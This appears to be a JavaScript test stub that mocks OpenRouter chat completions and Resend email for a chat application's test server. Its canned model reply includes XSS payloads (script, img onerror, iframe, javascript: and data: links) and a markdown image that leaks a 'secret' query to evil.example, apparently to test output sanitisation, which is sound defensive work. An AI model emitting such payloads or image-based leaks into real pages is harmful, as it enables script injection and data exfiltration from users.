// Preloaded into the test server: stands in for OpenRouter and Resend.
import { appendFileSync } from "node:fs";

const realFetch = globalThis.fetch;
const REPLY = [
  "## Reversing a list\n\nUse `reversed()`. See [the docs](https://docs.python.org).",
  "```python\ndef newest(items):\n    return items[::-1]\n```",
  "| Method | Copies |\n| --- | --- |\n| slice | yes |",
  "![pixel](https://evil.example/leak.png?q=secret)",
  "<img src=x onerror=\"window.pwned=1\"><script>window.pwned=1</script><iframe src=\"https://evil.example\"></iframe>",
  "[click me](javascript:window.pwned=1) [data](data:text/html,<script>window.pwned=1</script>)",
  "Done.",
].join("\n\n");

globalThis.fetch = async (input, init) => {
  const url = String(input?.url ?? input);
  if (url.includes("api.resend.com")) {
    appendFileSync(process.env.STUB_MAIL, `${init.body}\n`);
    return Response.json({ id: "stub" });
  }
  if (!url.includes("openrouter.ai")) return realFetch(input, init);

  const body = JSON.parse(init.body);
  const base = { id: "x", created: 1, model: body.model, provider: "stub" };
  const usage = { prompt_tokens: 11, completion_tokens: 7, total_tokens: 18 };
  if (!body.stream) {
    return Response.json({
      ...base,
      object: "chat.completion",
      choices: [{ index: 0, message: { role: "assistant", content: "Reversing a list" }, finish_reason: "stop" }],
      usage,
    });
  }
  const last = JSON.stringify(body.messages.at(-1));
  if (last.includes("FAIL_MODEL")) {
    return Response.json({ error: { message: "upstream-internal-detail", code: 400 } }, { status: 400 });
  }
  const slow = last.includes("slow");
  const parts = slow ? Array.from({ length: 200 }, (_, i) => `word${i} `) : REPLY.match(/[\s\S]{1,60}/g);
  const event = (delta, finish_reason, extra) =>
    new TextEncoder().encode(
      `data: ${JSON.stringify({ ...base, object: "chat.completion.chunk", choices: [{ index: 0, delta, finish_reason }], ...extra })}\n\n`,
    );
  return new Response(
    new ReadableStream({
      async start(stream) {
        try {
          for (const content of parts) {
            if (init.signal?.aborted) throw init.signal.reason;
            stream.enqueue(event({ role: "assistant", content }, null));
            if (slow) await new Promise((r) => setTimeout(r, 100));
          }
          stream.enqueue(event({}, "stop", { usage }));
          stream.close();
        } catch (error) {
          stream.error(error);
        }
      },
    }),
    { headers: { "Content-Type": "text/event-stream" } },
  );
};
